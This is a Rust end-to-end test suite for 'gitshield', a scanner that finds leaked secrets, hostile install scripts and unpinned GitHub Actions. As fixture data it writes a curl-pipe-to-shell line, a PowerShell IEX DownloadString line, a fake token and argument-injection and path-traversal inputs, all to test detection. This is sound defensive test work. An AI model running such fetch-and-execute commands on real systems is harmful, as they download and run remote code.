//! End-to-end tests of the `gitshield` binary.
//!
//! Every test runs in temporary directories with its own GITSHIELD_HOME, and
//! GitHub interactions go to a local mock server. Nothing touches the real
//! machine configuration, real repositories or the network.

use assert_cmd::Command;
use predicates::prelude::*;
use std::path::Path;

const FIXTURE_SAMPLE: &str =
    "GitShield harmless test fixture: this file simulates a known-bad sample for detection tests.\n";

/// A GitHub token-shaped value built at runtime so it never appears in source.
fn fake_token() -> String {
    format!("ghp_{}{}", "Q1w2E3r4T5y6U7i8O9p0", "A1s2D3f4G5h6J7k8")
}

struct Env {
    home: tempfile::TempDir,
    empty_path: tempfile::TempDir,
}

impl Env {
    fn new() -> Env {
        Env {
            home: tempfile::tempdir().unwrap(),
            empty_path: tempfile::tempdir().unwrap(),
        }
    }

    /// A command isolated from the user's credentials and configuration.
    fn cmd(&self) -> Command {
        let mut c = Command::cargo_bin("gitshield").unwrap();
        c.env("GITSHIELD_HOME", self.home.path())
            .env_remove("GITSHIELD_GITHUB_TOKEN")
            .env_remove("GH_TOKEN")
            .env_remove("GITHUB_TOKEN")
            .env_remove("GITSHIELD_GITHUB_API_URL")
            .env_remove("GITHUB_STEP_SUMMARY");
        c
    }

    /// Same, but without any tools on PATH (so the GitHub CLI is not found).
    fn cmd_without_tools(&self) -> Command {
        let mut c = self.cmd();
        c.env("PATH", self.empty_path.path());
        c
    }

    fn reports(&self) -> Vec<std::path::PathBuf> {
        std::fs::read_dir(self.home.path().join("reports"))
            .map(|d| d.filter_map(|e| e.ok()).map(|e| e.path()).collect())
            .unwrap_or_default()
    }
}

fn git(dir: &Path, args: &[&str]) {
    let st = std::process::Command::new("git")
        .args([
            "-c",
            "commit.gpgsign=false",
            "-c",
            "core.hooksPath=.nohooks",
        ])
        .args([
            "-c",
            "user.name=GitShield Test",
            "-c",
            "user.email=test@example.invalid",
        ])
        .args(args)
        .current_dir(dir)
        .output()
        .unwrap();
    assert!(
        st.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&st.stderr)
    );
}

#[test]
fn version_and_help() {
    let e = Env::new();
    e.cmd()
        .arg("version")
        .assert()
        .success()
        .stdout(predicate::str::contains("gitshield ").and(predicate::str::contains("rules:")));
    e.cmd().arg("--help").assert().success().stdout(
        predicate::str::contains("inspect")
            .and(predicate::str::contains("defend"))
            .and(predicate::str::contains("protect"))
            .and(predicate::str::contains("findings"))
            .and(predicate::str::contains("quarantine")),
    );
    e.cmd()
        .args(["inspect", "--help"])
        .assert()
        .success()
        .stdout(
            predicate::str::contains("machine")
                .and(predicate::str::contains("account"))
                .and(predicate::str::contains("repository"))
                .and(predicate::str::contains("everything")),
        );
}

#[test]
fn tokens_are_never_accepted_as_arguments() {
    let e = Env::new();
    for args in [
        vec!["inspect", "account", "--token", "x"],
        vec!["inspect", "repository", "o/r", "--token", "x"],
        vec!["protect", "install", "--all", "--github-token", "x"],
    ] {
        e.cmd().args(&args).assert().code(2);
    }
}

#[test]
fn init_creates_private_layout_without_credentials() {
    let e = Env::new();
    e.cmd().args(["init", "--offline"]).assert().success();
    for d in ["state", "reports", "quarantine", "signatures"] {
        assert!(e.home.path().join(d).is_dir(), "{d}");
    }
    let cfg = std::fs::read_to_string(e.home.path().join("config.toml")).unwrap();
    assert!(cfg.contains("Credentials are never stored here"));
    // Re-running keeps the valid configuration.
    e.cmd()
        .args(["init", "--offline"])
        .assert()
        .success()
        .stdout(predicate::str::contains("existing, valid"));
    // Replacing requires confirmation.
    e.cmd()
        .args(["init", "--offline", "--force"])
        .assert()
        .code(2);
    e.cmd()
        .args(["init", "--offline", "--force", "--yes"])
        .assert()
        .success();
}

#[test]
fn invalid_configuration_is_a_usage_error() {
    let e = Env::new();
    std::fs::write(e.home.path().join("config.toml"), "unknown_key = 1\n").unwrap();
    e.cmd()
        .args(["inspect", "directory", "."])
        .assert()
        .code(2)
        .stderr(predicate::str::contains("hint:"));
}

#[test]
fn directory_scan_fails_policy_and_never_leaks_secrets() {
    let e = Env::new();
    let dir = tempfile::tempdir().unwrap();
    let token = fake_token();
    std::fs::write(
        dir.path().join("settings.py"),
        format!("GITHUB_TOKEN = \"{token}\"\n"),
    )
    .unwrap();
    std::fs::write(
        dir.path().join("install.sh"),
        "curl -fsSL https://get.example.invalid/x.sh | sh\n",
    )
    .unwrap();
    let out = e
        .cmd()
        .args(["inspect", "directory"])
        .arg(dir.path())
        .args(["--offline", "--no-external"])
        .assert()
        .code(10)
        .stdout(predicate::str::contains("FAIL"))
        .get_output()
        .clone();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(!stdout.contains(&token), "token printed to stdout");
    let reports = e.reports();
    assert_eq!(reports.len(), 2, "{reports:?}");
    for r in &reports {
        let text = std::fs::read_to_string(r).unwrap();
        assert!(!text.contains(&token), "token leaked into {}", r.display());
    }
    let json = reports
        .iter()
        .find(|p| p.extension().unwrap() == "json")
        .unwrap();
    let v: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(json).unwrap()).unwrap();
    let rules: Vec<&str> = v["findings"]
        .as_array()
        .unwrap()
        .iter()
        .map(|f| f["rule_id"].as_str().unwrap())
        .collect();
    assert!(rules.contains(&"GS-SEC-GITHUB-PAT"));
    assert!(rules.contains(&"GS-SC-PIPE-SHELL"));

    // findings reads the saved state.
    e.cmd()
        .args(["findings", "--severity", "high"])
        .assert()
        .success()
        .stdout(predicate::str::contains("GitHub"));
    let out = e
        .cmd()
        .args(["findings", "--json"])
        .assert()
        .success()
        .get_output()
        .stdout
        .clone();
    let list: serde_json::Value = serde_json::from_slice(&out).unwrap();
    assert!(list.as_array().unwrap().len() >= 2);
    assert!(!String::from_utf8_lossy(&out).contains(&token));

    // report create regenerates HTML from the saved state.
    e.cmd()
        .args([
            "report",
            "create",
            "--kind",
            "directory",
            "--format",
            "html",
        ])
        .assert()
        .success()
        .stdout(predicate::str::contains("HTML report"));
}

#[test]
fn empty_directory_passes_without_claiming_it_is_clean() {
    let e = Env::new();
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("README.md"), "# hello\n").unwrap();
    e.cmd()
        .args(["inspect", "directory"])
        .arg(dir.path())
        .args(["--offline", "--no-external", "--format", "json"])
        .assert()
        .code(0)
        .stdout(
            predicate::str::contains("not a guarantee")
                .and(predicate::str::contains("100% secure").not())
                .and(predicate::str::contains("malware-free").not()),
        );
}

#[test]
fn usage_errors_have_exit_code_2() {
    let e = Env::new();
    e.cmd()
        .args(["inspect", "directory", "does/not/exist"])
        .assert()
        .code(2);
    e.cmd()
        .args(["inspect", "repository", "../etc"])
        .assert()
        .code(2);
    e.cmd()
        .args(["inspect", "directory", ".", "--base", "HEAD"])
        .assert()
        .code(2);
    e.cmd()
        .args([
            "inspect",
            "directory",
            ".",
            "--base",
            "--upload-pack=x",
            "--head",
            "HEAD",
        ])
        .assert()
        .code(2);
    e.cmd()
        .args(["findings"])
        .assert()
        .code(2)
        .stderr(predicate::str::contains("no scan results"));
    e.cmd()
        .args(["quarantine", "restore", "not-an-id"])
        .assert()
        .code(2);
    e.cmd().args(["protect", "install"]).assert().code(2);
}

#[test]
fn missing_credentials_exit_code_3() {
    let e = Env::new();
    e.cmd_without_tools()
        .args(["inspect", "account"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("gh auth login"));
}

#[test]
fn ci_mode_uses_base_policy_and_publishes_summary() {
    let e = Env::new();
    let repo = tempfile::tempdir().unwrap();
    let p = repo.path();
    git(p, &["init", "-q", "-b", "main"]);
    std::fs::write(p.join("README.md"), "base\n").unwrap();
    git(p, &["add", "."]);
    git(p, &["commit", "-q", "-m", "base"]);
    // The change under review tries to silence GitShield via its own policy.
    std::fs::write(p.join(".gitshield.toml"), "ignore_paths = [\"**\"]\n").unwrap();
    std::fs::write(
        p.join("payload.ps1"),
        "IEX (New-Object Net.WebClient).DownloadString('http://x.invalid/a')\n",
    )
    .unwrap();
    git(p, &["add", "."]);
    git(p, &["commit", "-q", "-m", "head"]);
    let summary = tempfile::NamedTempFile::new().unwrap();
    let out = e
        .cmd()
        .env("GITHUB_STEP_SUMMARY", summary.path())
        .env("GITHUB_EVENT_NAME", "pull_request")
        .args(["inspect", "directory"])
        .arg(p)
        .args([
            "--ci",
            "--base",
            "HEAD~1",
            "--head",
            "HEAD",
            "--offline",
            "--no-external",
            "--format",
            "json",
        ])
        .assert()
        .code(10)
        .get_output()
        .stdout
        .clone();
    let stdout = String::from_utf8_lossy(&out);
    assert!(stdout.contains("::error file=payload.ps1"), "{stdout}");
    let md = std::fs::read_to_string(summary.path()).unwrap();
    assert!(md.contains("## GitShield: FAIL"), "{md}");
    assert!(md.contains("PowerShell"));
    // Locally (no --ci), the working-tree policy applies and ignores everything.
    e.cmd()
        .args(["inspect", "directory"])
        .arg(p)
        .args([
            "--offline",
            "--no-external",
            "--format",
            "json",
            "--history",
            "0",
        ])
        .assert()
        .code(0);
}

#[test]
fn machine_quarantine_and_restore_round_trip() {
    let e = Env::new();
    let dir = tempfile::tempdir().unwrap();
    let sample = dir.path().join("sample.bin");
    std::fs::write(&sample, FIXTURE_SAMPLE).unwrap();
    let scan = |e: &Env| {
        e.cmd()
            .args([
                "inspect",
                "machine",
                "--skip-system",
                "--skip-temp",
                "--skip-dev",
                "--format",
                "json",
                "--path",
            ])
            .arg(dir.path())
            .assert()
    };
    scan(&e)
        .code(10)
        .stdout(predicate::str::contains("GitShield harmless test sample"));
    // Dry run changes nothing.
    e.cmd()
        .args(["defend", "machine", "--dry-run", "--format", "json"])
        .assert()
        .success();
    assert!(sample.exists());
    // Without --yes in a non-interactive session nothing happens.
    e.cmd()
        .args(["defend", "machine", "--format", "json"])
        .assert()
        .code(2);
    assert!(sample.exists());
    e.cmd()
        .args(["defend", "machine", "--yes", "--format", "json"])
        .assert()
        .success();
    assert!(!sample.exists());
    let list = e
        .cmd()
        .args(["quarantine", "list"])
        .assert()
        .success()
        .get_output()
        .stdout
        .clone();
    let list = String::from_utf8_lossy(&list).to_string();
    let id = list
        .lines()
        .nth(1)
        .unwrap()
        .split_whitespace()
        .next()
        .unwrap()
        .to_string();
    assert!(id.starts_with("GS-"));
    // The vault does not contain the plain sample.
    for entry in walk(e.home.path().join("quarantine").as_path()) {
        let bytes = std::fs::read(&entry).unwrap();
        assert!(
            !String::from_utf8_lossy(&bytes).contains("harmless test fixture"),
            "{}",
            entry.display()
        );
    }
    // Restore never overwrites an existing file.
    std::fs::write(&sample, "someone else's file").unwrap();
    e.cmd()
        .args(["quarantine", "restore", &id, "--yes"])
        .assert()
        .code(1);
    std::fs::remove_file(&sample).unwrap();
    e.cmd()
        .args(["quarantine", "restore", &id, "--yes"])
        .assert()
        .success();
    assert_eq!(std::fs::read_to_string(&sample).unwrap(), FIXTURE_SAMPLE);
    // Stale or changed files are not quarantined: modify and try again.
    scan(&e).code(10);
    std::fs::write(&sample, "changed after the scan").unwrap();
    e.cmd()
        .args(["defend", "machine", "--yes", "--format", "json"])
        .assert()
        .success()
        .stderr(predicate::str::contains("changed since the inspection"));
    assert!(sample.exists());
}

fn walk(dir: &Path) -> Vec<std::path::PathBuf> {
    let mut out = Vec::new();
    if let Ok(rd) = std::fs::read_dir(dir) {
        for e in rd.flatten() {
            let p = e.path();
            if p.is_dir() {
                out.extend(walk(&p));
            } else if p.extension().is_some_and(|x| x == "gsq") {
                out.push(p);
            }
        }
    }
    out
}

mod github_mock {
    use super::*;
    use flate2::write::GzEncoder;

    const SHA: &str = "0123456789abcdef0123456789abcdef01234567";

    fn tarball(files: &[(&str, String)]) -> Vec<u8> {
        let mut b = tar::Builder::new(GzEncoder::new(Vec::new(), flate2::Compression::fast()));
        for (path, content) in files {
            let mut h = tar::Header::new_gnu();
            h.set_size(content.len() as u64);
            h.set_mode(0o644);
            h.set_entry_type(tar::EntryType::Regular);
            h.set_cksum();
            b.append_data(&mut h, format!("o-r-x/{path}"), content.as_bytes())
                .unwrap();
        }
        b.into_inner().unwrap().finish().unwrap()
    }

    fn mock_repo(s: &mut mockito::ServerGuard) {
        let wf = "on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: some/action@v1\n";
        s.mock("GET", "/repos/o/r")
            .with_body(r#"{"full_name":"o/r","name":"r","default_branch":"main","private":false,"owner":{"login":"o"},"permissions":{"admin":true,"push":true}}"#)
            .create();
        s.mock("GET", "/repos/o/r/commits/main")
            .with_body(format!(r#"{{"sha":"{SHA}"}}"#))
            .create();
        s.mock("GET", format!("/repos/o/r/tarball/{SHA}").as_str())
            .with_body(tarball(&[(".github/workflows/ci.yml", wf.to_string())]))
            .create();
        s.mock(
            "GET",
            format!("/repos/o/r/commits?sha={SHA}&per_page=100").as_str(),
        )
        .with_body("[]")
        .create();
        use base64::Engine as _;
        s.mock("GET", format!("/repos/o/r/contents/.github/workflows/ci.yml?ref={SHA}").as_str())
            .with_body(
                serde_json::json!({"type":"file","content": base64::engine::general_purpose::STANDARD.encode(wf)})
                    .to_string(),
            )
            .create();
        s.mock("GET", "/repos/some/action/commits/v1")
            .with_body(r#"{"sha":"abcdefabcdefabcdefabcdefabcdefabcdefabcd"}"#)
            .create();
    }

    fn with_api(e: &Env, s: &mockito::ServerGuard) -> Command {
        let mut c = e.cmd_without_tools();
        c.env("GITSHIELD_GITHUB_TOKEN", "mock-token")
            .env("GITSHIELD_GITHUB_API_URL", s.url());
        c
    }

    #[test]
    fn api_url_override_must_be_https_or_local() {
        let e = Env::new();
        e.cmd()
            .env("GITSHIELD_GITHUB_TOKEN", "t")
            .env("GITSHIELD_GITHUB_API_URL", "http://evil.example")
            .args(["inspect", "repository", "o/r"])
            .assert()
            .code(2);
    }

    #[test]
    fn repository_inspection_and_dry_run_remediation() {
        let e = Env::new();
        let mut s = mockito::Server::new();
        mock_repo(&mut s);
        let no_writes = s.mock("POST", mockito::Matcher::Any).expect(0).create();
        with_api(&e, &s)
            .args([
                "inspect",
                "repository",
                "o/r",
                "--offline",
                "--no-external",
                "--no-settings",
                "--history",
                "0",
                "--format",
                "json",
            ])
            .assert()
            .code(predicate::in_iter([0, 10]))
            .stdout(predicate::str::contains("some/action@v1"));
        let out = with_api(&e, &s)
            .args([
                "defend",
                "repository",
                "o/r",
                "--dry-run",
                "--offline",
                "--format",
                "json",
            ])
            .assert()
            .success()
            .get_output()
            .stdout
            .clone();
        let out = String::from_utf8_lossy(&out);
        assert!(
            out.contains(
                "+      - uses: some/action@abcdefabcdefabcdefabcdefabcdefabcdefabcd # v1"
            ),
            "{out}"
        );
        assert!(out.contains("Dry run"));
        no_writes.assert();
    }

    #[test]
    fn protect_install_dry_run_shows_plan_and_changes_nothing() {
        let e = Env::new();
        let mut s = mockito::Server::new();
        s.mock("GET", "/user")
            .with_body(r#"{"login":"o","type":"User"}"#)
            .create();
        s.mock("GET", "/repos/sDivyabanu/GitShield/commits/main")
            .with_body(format!(r#"{{"sha":"{}"}}"#, "b".repeat(40)))
            .create();
        s.mock("GET", "/repos/o/r")
            .with_body(r#"{"full_name":"o/r","name":"r","default_branch":"main","permissions":{"push":true}}"#)
            .create();
        s.mock(
            "GET",
            "/repos/o/r/contents/.github/workflows/gitshield.yml?ref=main",
        )
        .with_status(404)
        .create();
        let no_writes = s.mock("POST", mockito::Matcher::Any).expect(0).create();
        let no_puts = s.mock("PUT", mockito::Matcher::Any).expect(0).create();
        with_api(&e, &s)
            .args(["protect", "install", "o/r", "--central", "--dry-run"])
            .assert()
            .success()
            .stdout(
                predicate::str::contains(
                    "o/r: open a pull request adding .github/workflows/gitshield.yml",
                )
                .and(predicate::str::contains(
                    "gitshield-security: create as PRIVATE",
                ))
                .and(predicate::str::contains("Dry run")),
            );
        no_writes.assert();
        no_puts.assert();
    }

    #[test]
    fn unauthorized_token_exit_code_3() {
        let e = Env::new();
        let mut s = mockito::Server::new();
        s.mock("GET", "/user").with_status(401).create();
        with_api(&e, &s)
            .args(["inspect", "account"])
            .assert()
            .code(3);
    }
}
